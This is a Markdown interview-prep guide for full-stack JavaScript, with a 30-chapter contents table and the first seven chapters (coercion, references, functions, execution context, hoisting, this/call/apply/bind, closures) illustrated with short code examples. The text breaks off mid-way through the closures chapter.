# Full-Stack (JS · React · Node · DB) Interview Guide: Everything in One Place

> ⏰ **Interview soon?** Start with [INTERVIEW-TOMORROW.md](INTERVIEW-TOMORROW.md): a revision plan and ready-to-speak answers.

> Generated from the `learn.md` files by `node build-guide.js`. Edit those files, not this one.

Chapters are ordered so that **each one only uses ideas from earlier chapters**. Read top to bottom.

After each chapter, practise in its folder: `questions.md` → `exercise.js` → `npm test -- <number>` → `solution.js`.

## 📚 Contents

| # | Chapter | Why it comes here | Practice folder |
|---|---|---|---|
| 1 | [Types, Coercion & Equality](#1-types-coercion--equality) | Needs nothing. Every later chapter assumes you know how values behave. | `09-tricky-output` |
| 2 | [Objects & References](#2-objects--references) | Spread/rest `...`, destructuring and "objects are shared by reference" are used in every chapter after this. | `07-objects` |
| 3 | [Functions as Values](#3-functions-as-values) | Callbacks, arrow functions and higher-order functions show up in `this`, closures, arrays and promises. | `05-functional` |
| 4 | [Execution Context, Call Stack & Memory](#4-execution-context-call-stack--memory) | Explains *why* hoisting and scope behave the way they do. Read it before Scope & Hoisting. | `10-execution-context` |
| 5 | [Scope & Hoisting](#5-scope--hoisting) | Builds on execution context (Chapter 4). Needed before `this` and closures. | `01-closures-scope` |
| 6 | [this, call, apply & bind](#6-this-call-apply--bind) | Closure helpers like `once` and `memoize` use `fn.apply(this, args)`, so learn this before closures. | `02-this-call-apply-bind` |
| 7 | [Closures](#7-closures) | Builds on scope (Chapter 5) and uses `apply` (Chapter 6). | `01-closures-scope` |
| 8 | [Prototypes & Classes](#8-prototypes--classes) | `new` is built using `Constructor.call(obj, ...)` from Chapter 6. | `03-prototypes` |
| 9 | [Array Methods](#9-array-methods) | Uses callbacks (Chapter 3). The polyfills live on `Array.prototype` (Chapter 8) and use `this` (Chapter 6). | `04-array-methods` |
| 10 | [Promises, async/await & the Event Loop](#10-promises-asyncawait--the-event-loop) | Uses callbacks and closures. Needed for fetch, timers, React effects and Node. | `06-promises-event-loop` |
| 11 | [Modern JS: Classes, Errors, Generators & Modules](#11-modern-js-classes-errors-generators--modules) | Async error handling needs promises (Chapter 10). Modules are needed for React and Node. | `11-modern-js` |
| 12 | [DOM, Rendering, Storage, Network & Security](#12-dom-rendering-storage-network--security) | `fetch` uses promises (Chapter 10). The DOM basics are needed before DOM events (Chapter 15). | `12-browser` |
| 13 | [HTML, CSS, Caching & Web Vitals](#13-html-css-caching--web-vitals) | Completes the browser picture from the previous chapter. Needs no JS beyond the basics. | `24-html-css` |
| 14 | [Currying, Compose, Debounce & Throttle](#14-currying-compose-debounce--throttle) | Combines closures (Chapter 7), `apply` (Chapter 6) and timers (Chapter 10). | `05-functional` |
| 15 | [Events, EventEmitter & LRU Cache](#15-events-eventemitter--lru-cache) | Uses the DOM (Chapter 12) plus callbacks, closures, classes and `Map`. | `08-patterns` |
| 16 | [React](#16-react) | Uses almost everything: closures (stale state), references (immutability), events, promises and modules. | `13-react` |
| 17 | [React: Advanced & Performance](#17-react-advanced--performance) | Builds directly on the React chapter: rendering internals, performance, auth, Redux Toolkit. | `16-react-advanced` |
| 18 | [Node.js & Express](#18-nodejs--express) | Builds on the event loop, modules and EventEmitter from earlier chapters. | `14-node-express` |
| 19 | [Express & REST API Design](#19-express--rest-api-design) | Deepens the Express basics: middleware order, error handling, REST, pagination, idempotency, webhooks. | `18-express-api` |
| 20 | [Authentication & Security](#20-authentication--security) | Uses middleware and cookies from the API chapter, plus XSS/CSRF from the browser chapter. | `19-auth-security` |
| 21 | [TypeScript](#21-typescript) | Typing React components and Express requests needs both of those chapters first. | `20-typescript` |
| 22 | [MongoDB & Mongoose](#22-mongodb--mongoose) | APIs need a database. Race conditions and duplicates connect back to idempotency. | `21-mongodb` |
| 23 | [SQL & Database Concepts](#23-sql--database-concepts) | Compare with MongoDB: joins, ACID, isolation and indexes (SQL Server syntax). | `22-sql` |
| 24 | [Node.js: Advanced & Production](#24-nodejs-advanced--production) | Scaling, caching, queues and slow-API fixes need Node, APIs and databases first. | `17-node-advanced` |
| 25 | [System Design & Architecture](#25-system-design--architecture) | Combines everything: APIs, auth, databases, caching, queues and scaling. | `23-system-design` |
| 26 | [Testing & Code Quality](#26-testing--code-quality) | Testing React, Express and services assumes you know all three. | `25-testing-quality` |
| 27 | [AWS, Docker & Deployment](#27-aws-docker--deployment) | How the whole system gets built, shipped and monitored. | `26-devops-aws` |
| 28 | [Coding Challenges](#28-coding-challenges) | Mixes every JS concept, so practise it near the end. | `15-coding-challenges` |
| 29 | [DSA Coding in JavaScript](#29-dsa-coding-in-javascript) | Classic algorithm warm-ups: patterns, Big-O, and how to talk while coding. | `27-dsa-coding` |
| 30 | [Your Projects & Behavioural Questions](#30-your-projects--behavioural-questions) | Last, because your project answers draw on every chapter above. | `28-projects-behavioral` |

---

# Part 1: Foundations

## 1. Types, Coercion & Equality

> **In one line:** JS automatically converts values between types (**coercion**). Knowing the few rules explains almost every "weird JS" interview question.

🧪 **Practice:** `09-tricky-output/`  ·  📌 **Why here:** Needs nothing. Every later chapter assumes you know how values behave.

### The types

**7 primitives** + objects:

| Type | Examples |
|---|---|
| `string` | `'hi'`, `` `hi` `` |
| `number` | `42`, `3.14`, `NaN`, `Infinity` |
| `bigint` | `10n` |
| `boolean` | `true`, `false` |
| `undefined` | a variable with no value yet |
| `null` | "intentionally empty" |
| `symbol` | `Symbol('id')`: a unique key |
| **object** | `{}`, `[]`, functions, dates... |

#### `null` vs `undefined`

- `undefined` → **JS** says "nothing assigned yet".
- `null` → **you** say "empty on purpose".

### `typeof`

```js
typeof 'hi'        // 'string'
typeof 42          // 'number'
typeof NaN         // 'number'    😅 "Not a Number" is a number
typeof true        // 'boolean'
typeof undefined   // 'undefined'
typeof null        // 'object'    🐛 a famous old bug
typeof []          // 'object'    → use Array.isArray([])
typeof {}          // 'object'
typeof (() => {})  // 'function'
```

### Truthy & falsy

In an `if`, every value becomes `true` or `false`.

There are only **8 falsy values**. Memorize them:

```js
false   0   -0   0n   ''   null   undefined   NaN
```

**Everything else is truthy**, including these surprises:

```js
'0'      // truthy (non-empty string)
'false'  // truthy
' '      // truthy (a space)
[]       // truthy (empty array)
{}       // truthy (empty object)
```

```js
if ([]) console.log('runs!'); // ✅ prints
```

### `==` vs `===`

| | `===` (strict) | `==` (loose) |
|---|---|---|
| Converts types? | ❌ no | ✅ yes, first |
| `1 === '1'` | `false` | `true` |
| Use it? | ✅ **always** | almost never |

The one useful `==`:

```js
if (value == null) { ... } // true for BOTH null and undefined
```

#### Why `==` is confusing

```js
'' == 0           // true
'0' == 0          // true
'' == '0'         // false 🤯 (not transitive!)
null == 0         // false
null == undefined // true
[] == false       // true
[] == ![]         // true 🤯
```

**How `[] == ![]` works:**

1. `![]` → arrays are truthy → `false`
2. `[] == false` → both converted to numbers
3. `[]` → `''` → `0`, and `false` → `0`
4. `0 == 0` → `true`

### Coercion with `+` and `-`

#### `+`: if either side is a string → **join as strings**

```js
'5' + 2        // '52'
2 + '5'        // '25'
1 + 2 + '3'    // '33'   (1 + 2 = 3 first, then '3' + '3')
'1' + 2 + 3    // '123'
```

#### `-`, `*`, `/`: **always convert to numbers**

```js
'5' - 2        // 3
'5' * '2'      // 10
'abc' - 1      // NaN
```

#### Objects and arrays → converted to strings first

```js
[] + []        // ''               ('' + '')
[] + {}        // '[object Object]'
[1, 2] + [3]   // '1,23'
```

#### Converting on purpose ✅

```js
Number('42')     // 42
Number('')       // 0
Number('12px')   // NaN
parseInt('12px') // 12 (reads until it can't)
String(42)       // '42'
Boolean('hi')    // true
!!'hi'           // true (shortcut)
+'42'            // 42 (shortcut)
```

### `NaN`

`NaN` = the result of a failed math operation.

```js
NaN === NaN              // false: the only value not equal to itself!
Number.isNaN(NaN)        // true ✅ correct way to check
Object.is(NaN, NaN)      // true
[NaN].includes(NaN)      // true
[NaN].indexOf(NaN)       // -1
```

> ⚠️ Global `isNaN('hello')` is `true` because it converts first. Prefer `Number.isNaN`.

### Number gotchas

```js
0.1 + 0.2 === 0.3        // false 😱
0.1 + 0.2                // 0.30000000000000004
```

Numbers are stored in binary, and `0.1` can't be represented exactly.

```js
Math.abs(0.1 + 0.2 - 0.3) < Number.EPSILON // ✅ true
```

💰 For money: store **paise/cents as integers** (`1999`, not `19.99`).

```js
Number.MAX_SAFE_INTEGER  // 9007199254740991 → bigger? use BigInt (123n)
1 / 0                    // Infinity
```

### Pass by value (always!)

JS **always** passes by value. For objects, that value **is a reference**.

```js
function update(num, obj) {
  num = 100;       // changes the local copy only
  obj.name = 'Bo'; // changes the shared object ✅ visible outside
  obj = {};        // re-points the local variable only
}

let n = 1;
const user = { name: 'Ana' };
update(n, user);

n;         // 1
user.name; // 'Bo'
```

### ✅ Key takeaways

- 7 primitives + objects. `typeof null` is `'object'` (a bug).
- **8 falsy values**: `false 0 -0 0n '' null undefined NaN`. Everything else is truthy, including `[]`, `{}` and `'0'`.
- Always use `===`. Only exception: `x == null`.
- `+` with a string → joins. `- * /` → numbers.
- `NaN !== NaN`; use `Number.isNaN`.
- `0.1 + 0.2 !== 0.3`: floating-point precision.

[⬆ Back to contents](#-contents)

---

## 2. Objects & References

> **In one line:** variables don't hold objects; they hold a **reference** (an address) to the object. Copying the variable copies the address, not the object.

🧪 **Practice:** `07-objects/`  ·  📌 **Why here:** Spread/rest `...`, destructuring and "objects are shared by reference" are used in every chapter after this.

### Primitives vs objects

| Primitives (copied by value) | Objects (shared by reference) |
|---|---|
| `string`, `number`, `boolean`, `null`, `undefined`, `bigint`, `symbol` | objects, arrays, functions, Maps, Sets, Dates... |

```js
// Primitive: a real copy
let a = 5;
let b = a;
b = 10;
a; // 5 ✅ unchanged

// Object: both point to the SAME object
const x = { n: 5 };
const y = x;
y.n = 10;
x.n; // 10 😱
```

```
x ──┐
    ├──▶ { n: 10 }   one object, two arrows
y ──┘
```

#### Comparing objects

`===` asks *"same object?"*, not *"same content?"*

```js
{ a: 1 } === { a: 1 }; // false: two different objects
const p = {};
const q = p;
p === q;               // true: same object
```

### Shallow copy 📄

Copies the **top level** only.

```js
const user = { name: 'Ana', address: { city: 'Pune' } };

const copy = { ...user };        // spread
const copy2 = Object.assign({}, user);
const arrCopy = [...someArray];
```

But nested objects are **still shared**:

```js
copy.name = 'Bo';              // ✅ original not affected
copy.address.city = 'Delhi';   // 😱 original's city also changes!
```

```
user.address ──┐
               ├──▶ { city: 'Delhi' }
copy.address ──┘
```

### Deep copy 📚

Copies **everything**, at every level.

#### Option 1: `structuredClone` ✅ (modern, built-in)

```js
const deep = structuredClone(user);
deep.address.city = 'Delhi';
user.address.city; // 'Pune' ✅
```

Handles Dates, Maps, Sets and circular references. Can't copy functions.

#### Option 2: `JSON.parse(JSON.stringify(obj))` ⚠️

Quick, but lossy:

| Value | Becomes |
|---|---|
| `Date` | a string |
| function, `undefined` | removed |
| `NaN`, `Infinity` | `null` |
| `Map`, `Set` | `{}` |
| circular reference | ❌ throws an error |

#### Option 3: write your own (interview question)

Recursion: if it's an object, copy each key by calling yourself again. You'll build it in `exercise.js`.

### Destructuring

Pull values out into variables.

```js
const user = { name: 'Ana', age: 25, city: 'Pune' };

const { name, age } = user;               // name = 'Ana', age = 25
const { name: userName } = user;          // rename → userName = 'Ana'
const { country = 'India' } = user;       // default value
const { name: n, ...rest } = user;        // rest = { age: 25, city: 'Pune' }

const [first, second] = ['a', 'b', 'c'];  // arrays: by position
const [, , third] = ['a', 'b', 'c'];      // skip items

// In function parameters (very common in React)
function greet({ name, age }) {
  return `${name} is ${age}`;
}
```

### Spread & rest: same `...`, opposite jobs

| | Spread (expands) | Rest (collects) |
|---|---|---|
| Arrays | `[...a, ...b]` | `const [x, ...others] = arr` |
| Objects | `{ ...obj, age: 30 }` | `const { id, ...others } = obj` |
| Functions | `fn(...args)` | `function fn(...args) {}` |

```js
// Update without mutating (React state style)
const updated = { ...user, age: 26 }; // later keys win
```

### Optional chaining `?.` & nullish coalescing `??`

```js
const user = { profile: null };

user.profile.name;          // ❌ TypeError: cannot read 'name' of null
user.profile?.name;         // ✅ undefined (stops safely)
user.getName?.();           // call only if it exists
user.tags?.[0];             // safe array access
```

#### `??` vs `||`

```js
const count = 0;

count || 10;  // 10 😱 → || replaces ANY falsy value (0, '', false)
count ?? 10;  // 0  ✅ → ?? replaces only null / undefined
```

> ✅ Use `??` for defaults when `0`, `''` or `false` are valid values.

### Useful `Object` methods

```js
const scores = { ana: 90, bo: 75 };

Object.keys(scores);    // ['ana', 'bo']
Object.values(scores);  // [90, 75]
Object.entries(scores); // [['ana', 90], ['bo', 75]]

// entries → transform → back to object
Object.fromEntries(
  Object.entries(scores).map(([k, v]) => [k, v + 5])
);
// { ana: 95, bo: 80 }

Object.hasOwn(scores, 'ana'); // true
```

### Locking objects 🔒

| | Add keys | Delete keys | Change values |
|---|---|---|---|
| `Object.freeze` | ❌ | ❌ | ❌ |
| `Object.seal` | ❌ | ❌ | ✅ |
| `Object.preventExtensions` | ❌ | ✅ | ✅ |

> ⚠️ All of these are **shallow**: nested objects can still be changed.

### `Map`, `Set`, `WeakMap`

#### `Map`: a better dictionary

```js
const m = new Map();
m.set('name', 'Ana');
m.set(42, 'a number key');
m.set({ id: 1 }, 'an object key'); // any type as key!
m.get('name'); // 'Ana'
m.size;        // 3
```

| | Object | Map |
|---|---|---|
| Key types | strings & symbols | **anything** |
| Size | `Object.keys(o).length` | `m.size` |
| Order | mostly insertion | always insertion |
| Frequent add/delete | ok | faster ✅ |

#### `Set`: unique values

```js
const s = new Set([1, 2, 2, 3]);
s.size;    // 3
s.has(2);  // true
[...new Set(arr)]; // remove duplicates
```

#### `WeakMap`

Keys must be objects, and they **don't stop garbage collection**. When the key object is gone, its entry disappears too. Used for caches and private data.

### ✅ Key takeaways

- Objects are shared by **reference**; `===` compares references.
- Spread = **shallow** copy. `structuredClone` = **deep** copy.
- Destructuring and spread/rest are everywhere in modern JS and React.
- `?.` for safe access, `??` for defaults that keep `0` and `''`.
- `Map` for any-type keys and frequent changes; `Set` for unique values.

[⬆ Back to contents](#-contents)

---

## 3. Functions as Values

> **In one line:** in JS, functions are values. You can pass them around, return them, and build new functions out of old ones.

🧪 **Practice:** `05-functional/`  ·  📌 **Why here:** Callbacks, arrow functions and higher-order functions show up in `this`, closures, arrays and promises.

### Arrow functions (quick primer)

You'll see arrows everywhere in this guide. Three ways to write a function:

```js
function add(a, b) { return a + b; }      // declaration
const add = function (a, b) { return a + b; }; // expression
const add = (a, b) => a + b;               // arrow
```

Arrow shortcuts:

```js
const double = x => x * 2;          // one param: () optional
const sum = (a, b) => a + b;        // one expression: auto-return
const make = () => ({ id: 1 });     // returning an object: wrap in ( )
const log = (msg) => {              // { } body: needs an explicit return
  console.log(msg);
};
```

| | Regular function | Arrow function |
|---|---|---|
| Own `this` | ✅ yes (depends on the call) | ❌ borrows it from outside |
| `arguments` object | ✅ | ❌ (use `...args`) |
| Can be used with `new` | ✅ | ❌ |

> 💡 That `this` difference is a big deal: Chapter 6 explains it.

### Functions are values

```js
const sayHi = () => 'hi';

const copy = sayHi;          // store in a variable
[sayHi, sayHi];              // put in an array
run(sayHi);                  // pass as an argument
function make() { return sayHi; } // return from a function
```

This is called **first-class functions**. Everything below builds on it.

### Higher-order functions

A **higher-order function** either:
- takes a function as an argument, or
- returns a function.

```js
[1, 2, 3].map((x) => x * 2);     // map takes a function ✅

const add = (a) => (b) => a + b; // returns a function ✅
add(2)(3); // 5
```

### Pure functions

A **pure** function:
1. gives the **same output** for the same input, and
2. doesn't change anything outside itself (**no side effects**).

```js
// ✅ Pure
const add = (a, b) => a + b;

// ❌ Impure: depends on and changes outside state
let total = 0;
const addToTotal = (n) => (total += n);
```

Pure functions are easy to test and safe to cache (that's why `memoize` works).

[⬆ Back to contents](#-contents)

---

# Part 2: How JavaScript Runs Your Code

## 4. Execution Context, Call Stack & Memory

> **In one line:** every time JS runs code, it creates an **execution context** (a box holding variables and `this`) and puts it on the **call stack**.

🧪 **Practice:** `10-execution-context/`  ·  📌 **Why here:** Explains *why* hoisting and scope behave the way they do. Read it before Scope & Hoisting.

### How JS runs your code

A **JS engine** runs your code. Chrome and Node use **V8**.

```
Your code → Parse → Compile (JIT) → Run
```

The engine doesn't just read line by line. It first **scans** the code, then runs it. That scan is why hoisting exists.

### Execution context 📦

An **execution context** is the environment a piece of code runs in. It holds:

- the **variables & functions** available
- a link to the **outer scope**
- the value of **`this`**

There are two main kinds:

| Kind | Created when |
|---|---|
| **Global** context | the script starts (only one) |
| **Function** context | **every time** a function is called |

### Two phases ⏱️

Every execution context is built in two phases.

#### Phase 1: Creation (memory) phase

JS scans the code and sets up memory:

- `var` → set to `undefined`
- `let` / `const` → registered but **uninitialised** (TDZ)
- function declarations → stored **completely**

#### Phase 2: Execution phase

Runs the code line by line, assigning real values.

#### Example

```js
var a = 10;
let b = 20;
function add(x, y) { return x + y; }
const result = add(a, b);
```

| Name | After creation phase | After execution phase |
|---|---|---|
| `a` | `undefined` | `10` |
| `b` | *uninitialised* (TDZ) | `20` |
| `add` | the whole function ✅ | the whole function |
| `result` | *uninitialised* (TDZ) | `30` |

That table **is** hoisting.

### The call stack 📚

The **call stack** keeps track of which function is running. Last in, first out, like a stack of plates.

```js
function first() {
  second();
  console.log('first done');
}
function second() {
  console.log('in second');
}
first();
```

```
Step 1        Step 2        Step 3        Step 4
                            ┌────────┐
              ┌────────┐    │ second │
┌────────┐    │ first  │    │ first  │    ┌────────┐
│ global │    │ global │    │ global │    │ global │  ...
└────────┘    └────────┘    └────────┘    └────────┘
              first()       second()      second returns
              called        called        → popped off
```

#### Stack overflow 💥

Recursion without a stop keeps adding plates until there's no room:

```js
function forever() { return forever(); }
forever();
// RangeError: Maximum call stack size exceeded
```

Every recursive function needs a **base case**.

### Lexical environment & scope chain 🔗

**Lexical** = based on **where code is written**, not where it's called.

Each execution context links to its **outer** environment. Looking up a variable walks that chain outward:

```js
const level = 'global';

function outer() {
  const level2 = 'outer';
  function inner() {
    console.log(level, level2); // found by walking outward
  }
  inner();
}
outer();
```

```
inner's scope → outer's scope → global scope → not found? ReferenceError
```

#### Written-in, not called-from

```js
const x = 'global';

function show() {
  console.log(x);
}

function run() {
  const x = 'local';
  show();          // prints 'global'!
}
run();
```

`show` was **written** in the global scope, so it looks there, not inside `run`.

> 💡 This is exactly why closures work: a function keeps its link to where it was written.

### Garbage collection 🗑️

JS frees memory **automatically**. You never call `free()`.

**The rule:** if a value can't be **reached** from the roots (global variables, the current call stack), it's garbage.

The algorithm is called **mark-and-sweep**:

1. **Mark:** start from the roots and mark everything reachable.
2. **Sweep:** delete everything not marked.

```js
let user = { name: 'Ana' };
user = null; // the object is now unreachable → collected
```

### Memory leaks 🚰

A leak = memory you no longer need but is **still reachable**, so it's never freed.

| Cause | Example | Fix |
|---|---|---|
| Accidental globals | `function f() { total = 5; }` (no `let`) | use strict mode, `let`/`const` |
| Forgotten timers | `setInterval` never cleared | `clearInterval` |
| Forgotten listeners | `addEventListener` on `window`, never removed | `removeEventListener` / cleanup in `useEffect` |
| Closures holding big data | a callback capturing a huge array | capture only what you need |
| Detached DOM nodes | removed from the page but still in a variable | set the variable to `null` |
| Ever-growing caches | `cache[key] = ...` forever | limit size (LRU), or `WeakMap` |

> 🗣️ In React, most leaks are effects that don't clean up timers, subscriptions or listeners.

### Strict mode 🚨

Add `'use strict';` at the top of a file or function. It turns silent mistakes into errors.

| | Sloppy mode | Strict mode |
|---|---|---|
| `x = 5` without declaring | creates a global 😱 | ❌ ReferenceError |
| `this` in a plain function call | `globalThis` | `undefined` |
| Assigning to a read-only property | silently ignored | ❌ TypeError |
| Duplicate parameter names | allowed | ❌ SyntaxError |

> ✅ **ES modules and `class` bodies are always strict.**

### ✅ Key takeaways

- An **execution context** is created for the global code and for **every function call**.
- It's built in 2 phases: **creation** (hoisting happens here) and **execution**.
- The **call stack** tracks running functions. Too deep → "Maximum call stack size exceeded".
- Scope is **lexical**: decided by where code is written.
- Garbage collection frees **unreachable** values (mark-and-sweep).
- Leaks = forgotten timers, listeners, globals, and growing caches.

### 🗣️ How to answer "What is an execution context?"

> "It's the environment in which JS code runs. A global one is created when the script starts, and a new one for every function call. Each is created in two phases: in the creation phase memory is set up (`var` as `undefined`, functions fully, `let`/`const` in the TDZ), which is what we call hoisting; then the execution phase runs the code. Contexts are managed on the call stack."

[⬆ Back to contents](#-contents)

---

## 5. Scope & Hoisting

> **In one line:** scope decides **where** a variable can be seen; hoisting decides **when** it can be used.

🧪 **Practice:** `01-closures-scope/`  ·  📌 **Why here:** Builds on execution context (Chapter 4). Needed before `this` and closures.

### Scope: where can a variable be seen?

Scope = the area of code where a variable exists.

```js
const app = 'global';            // global scope: visible everywhere

function greet() {
  const name = 'Ana';            // function scope: only inside greet
  if (true) {
    const msg = 'hi';            // block scope: only inside these { }
    console.log(app, name, msg); // ✅ all visible
  }
  console.log(msg);              // ❌ ReferenceError
}
```

**Rule:** inner code can see outer variables. Outer code can't see inner variables.

Think of it as one-way glass 🪟: you can look *out*, not *in*.

### `var` vs `let` vs `const`

| | `var` | `let` | `const` |
|---|---|---|---|
| Scope | function | block `{ }` | block `{ }` |
| Re-assign? | ✅ | ✅ | ❌ |
| Re-declare? | ✅ | ❌ | ❌ |
| Before its line | `undefined` | ❌ error (TDZ) | ❌ error (TDZ) |

```js
if (true) {
  var a = 1;
  let b = 2;
}
console.log(a); // 1 → var ignores blocks
console.log(b); // ❌ ReferenceError
```

> ✅ **Use `const` by default, `let` when you need to re-assign. Avoid `var`.**

`const` doesn't freeze objects. It only stops re-assigning the variable:

```js
const user = { name: 'Ana' };
user.name = 'Bo';   // ✅ allowed (changing the object)
user = {};          // ❌ TypeError (re-assigning the variable)
```

### Hoisting: declarations move up

Before running your code, JS scans it and registers all declarations. It feels like they were "moved to the top".

#### `var` is hoisted as `undefined`

```js
console.log(x); // undefined (not an error!)
var x = 5;
```

JS sees it like this:

```js
var x;          // hoisted
console.log(x); // undefined
x = 5;
```

#### `let` / `const` are hoisted, but locked 🔒

```js
console.log(y); // ❌ ReferenceError: Cannot access 'y' before initialization
let y = 5;
```

The time between the start of the scope and the `let` line is called the **Temporal Dead Zone (TDZ)**. You can't touch the variable there.

#### Functions

```js
sayHi();                       // ✅ works: declarations are fully hoisted
function sayHi() { console.log('hi'); }

sayBye();                      // ❌ TypeError: sayBye is not a function
var sayBye = function () {};   // only `var sayBye` is hoisted (as undefined)
```

| Kind | Hoisted? |
|---|---|
| `function foo() {}` | ✅ fully, with its body |
| `var foo = function () {}` | only the name, as `undefined` |
| `const foo = () => {}` | name only, in the TDZ |

[⬆ Back to contents](#-contents)

---

## 6. this, call, apply & bind

> **In one line:** `this` is decided by **how a function is called**, not where it is written.

🧪 **Practice:** `02-this-call-apply-bind/`  ·  📌 **Why here:** Closure helpers like `once` and `memoize` use `fn.apply(this, args)`, so learn this before closures.

### What is `this`?

`this` is a special word inside a function that points to an object: usually "the object that called me".

```js
const user = {
  name: 'Ana',
  greet() {
    return 'Hi ' + this.name;
  },
};

user.greet(); // 'Hi Ana' → this = user
```

The same function can get a **different `this`** depending on how you call it. That's the whole topic.

### The 4 rules (+ arrows)

Look at the **call site**: the line where the function is called.

#### Rule 1: Method call → the object before the dot

```js
user.greet();        // this = user
```

#### Rule 2: Plain call → nothing (`undefined` / global)

```js
const fn = user.greet;
fn();                // this = undefined (strict) or globalThis (sloppy)
```

There's no object before the dot, so `this` is lost 😢.

#### Rule 3: `call` / `apply` / `bind` → you choose

```js
user.greet.call({ name: 'Bo' }); // this = { name: 'Bo' }
```

#### Rule 4: `new` → a brand-new object

```js
function Person(name) {
  this.name = name; // this = the new empty object
}
const p = new Person('Cy');
```

#### Arrow functions → no own `this`

Arrows **borrow** `this` from the code around them, and you can't change it.

```js
const timer = {
  seconds: 0,
  start() {
    setInterval(() => {
      this.seconds++;   // ✅ arrow → uses start()'s this = timer
    }, 1000);
  },
};
```

#### Cheat sheet

| How it's called | `this` is |
|---|---|
| `obj.fn()` | `obj` |
| `fn()` | `undefined` (strict) / `globalThis` |
| `fn.call(x)` / `fn.apply(x)` / `fn.bind(x)()` | `x` |
| `new Fn()` | the new object |
| arrow function | `this` of the surrounding code |

**Priority** if several apply: `new` > `bind/call/apply` > `obj.fn()` > plain call.

### The most common bug: losing `this`

```js
const user = {
  name: 'Ana',
  greet() { console.log('Hi ' + this.name); },
};

setTimeout(user.greet, 1000); // 'Hi undefined' 😱
```

You passed the **function**, not the call. `setTimeout` later calls it as a plain `fn()`, so Rule 2 applies.

**Fixes:**

```js
setTimeout(() => user.greet(), 1000);   // ✅ wrap in an arrow
setTimeout(user.greet.bind(user), 1000); // ✅ bind
```

Same problem in React class components and in event listeners.

### `call`, `apply`, `bind`

All three let you **choose `this`**. They differ in *how you pass arguments* and *when the function runs*.

```js
function introduce(greeting, punctuation) {
  return `${greeting}, I'm ${this.name}${punctuation}`;
}

const ana = { name: 'Ana' };
```

#### `call`: run now, args one by one

```js
introduce.call(ana, 'Hello', '!');
// "Hello, I'm Ana!"
```

#### `apply`: run now, args as an array

```js
introduce.apply(ana, ['Hello', '!']);
// "Hello, I'm Ana!"
```

> 💡 Memory trick: **A**pply = **A**rray. **C**all = **C**ommas.

#### `bind`: don't run, return a new function

```js
const anaIntro = introduce.bind(ana);
anaIntro('Hey', '?');
// "Hey, I'm Ana?"
```

#### Side by side

| | Runs immediately? | Arguments | Returns |
|---|---|---|---|
| `call` | ✅ yes | `fn.call(this, a, b)` | the result |
| `apply` | ✅ yes | `fn.apply(this, [a, b])` | the result |
| `bind` | ❌ no | `fn.bind(this, a, b)` | a **new function** |

### Real uses

#### Borrowing a method

```js
const arrayLike = { 0: 'a', 1: 'b', length: 2 };
Array.prototype.map.call(arrayLike, (x) => x.toUpperCase());
// ['A', 'B']
```

#### Spreading an array into arguments (old way)

```js
Math.max.apply(null, [3, 9, 2]); // 9
Math.max(...[3, 9, 2]);          // 9, the modern way
```

#### Partial application with `bind`

`bind` can also **pre-fill arguments**:

```js
function multiply(a, b) { return a * b; }

const double = multiply.bind(null, 2); // a is fixed to 2
double(5);  // 10
double(10); // 20
```

#### Fixing `this` once

```js
class Button {
  constructor() {
    this.label = 'OK';
    this.handleClick = this.handleClick.bind(this); // fixed forever
  }
  handleClick() { console.log(this.label); }
}
```

### `bind` is permanent

```js
function show() { return this.x; }

const bound = show.bind({ x: 1 });
bound.call({ x: 2 });      // 1: call can't override bind
bound.bind({ x: 3 })();    // 1: neither can a second bind
```

Only `new` can override a bound `this`.

### How does `call` work inside? (asked in interviews)

The trick: **calling a function as a method sets `this`** (Rule 1).

So to call `fn` with `this = obj`:

1. Put `fn` on `obj` temporarily.
2. Call `obj.fn()`.
3. Delete it.

```js
Function.prototype.myCall = function (context, ...args) {
  context = context ?? globalThis;
  const key = Symbol();       // unique key, so we don't overwrite anything
  context[key] = this;        // `this` here is the function itself
  const result = context[key](...args);
  delete context[key];
  return result;
};
```

You'll build this (plus `myApply` and `myBind`) in `exercise.js`.

### ✅ Key takeaways

- `this` depends on the **call**, not the definition.
- Lost `this` → you passed `obj.fn` somewhere instead of calling `obj.fn()`.
- **Arrows** have no `this` of their own: great for callbacks, bad for object methods.
- `call` = commas, `apply` = array, `bind` = returns a new function for later.
- `bind` can also pre-fill arguments (partial application).

### 🗣️ How to answer "Difference between call, apply and bind?"

> "All three set `this` for a function. `call` and `apply` invoke it immediately: `call` takes arguments one by one, `apply` takes them as an array. `bind` doesn't invoke it; it returns a new function with `this` permanently set, and it can also pre-fill arguments."

[⬆ Back to contents](#-contents)

---

## 7. Closures

> **In one line:** a closure is a function that *remembers* the variables around it, even after the outer function has finished.

🧪 **Practice:** `01-closures-scope/`  ·  📌 **Why here:** Builds on scope (Chapter 5) and uses `apply` (Chapter 6).

### Closures 🎒

A function **carries a backpack** with every variable it could see when it was created.

```js
function makeCounter() {
  let count = 0;           // lives in the backpack

  return function () {
    count++;
    return count;
  };
}

const counter = makeCounter(); // makeCounter has finished...
counter(); // 1               // ...but count is still alive!
counter(); // 2
counter(); // 3
```

Why doesn't `count` disappear? Because the returned function still uses it. JS keeps it alive as long as something references it.

#### Each call = a new backpack

```js
const a = makeCounter();
const b = makeCounter();

a(); // 1
a(); // 2
b(); // 1  ← separate count
```

### Why closures are useful

#### ✅ Private data

Nobody outside can touch `balance` directly:

```js
function createWallet() {
  let balance = 0;
  return {
    deposit: (amt) => (balance += amt),
    getBalance: () => balance,
  };
}

const w = createWallet();
w.deposit(50);
w.getBalance(); // 50
w.balance;      // undefined: it's private
```

#### ✅ Remembering state between calls

```js
function once(fn) {
  let done = false;
  return (...args) => {
    if (!done) {
      done = true;
      return fn(...args);
    }
  };
}

const init = once(() => console.log('Initialized!'));
init(); // Initialized!
init(); // (nothing)
```

#### ✅ Function factories

```js
const multiplier = (n) => (x) => x * n;

const double = multiplier(2);
const triple = multiplier(3);
double(5); // 10
triple(5); // 15
```

Also used in: event handlers, `debounce`, `memoize`, React hooks.

### The famous loop question

```js
for (var i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 100);
}
// 3 3 3 😱
```

**Why?** `var` creates **one** `i` shared by all callbacks. When they run, the loop has finished and `i` is `3`.

**Fix 1:** use `let`. It creates a **new** `i` for each loop round.

```js
for (let i = 0; i < 3; i++) {
  setTimeout(() => console.log(i), 100);
}
// 0 1 2 ✅
```

**Fix 2 (old school):** an IIFE gives each callback its own copy.

```js
for (var i = 0; i < 3; i++) {
  (function (j) {
    setTimeout(() => console.log(j), 100);
  })(i);
}
// 0 1 2 ✅
```

> **IIFE** = Immediately Invoked Function Expression: a function that runs right where it's defined: `(function () { ... })()`.

### A watch-out: memory

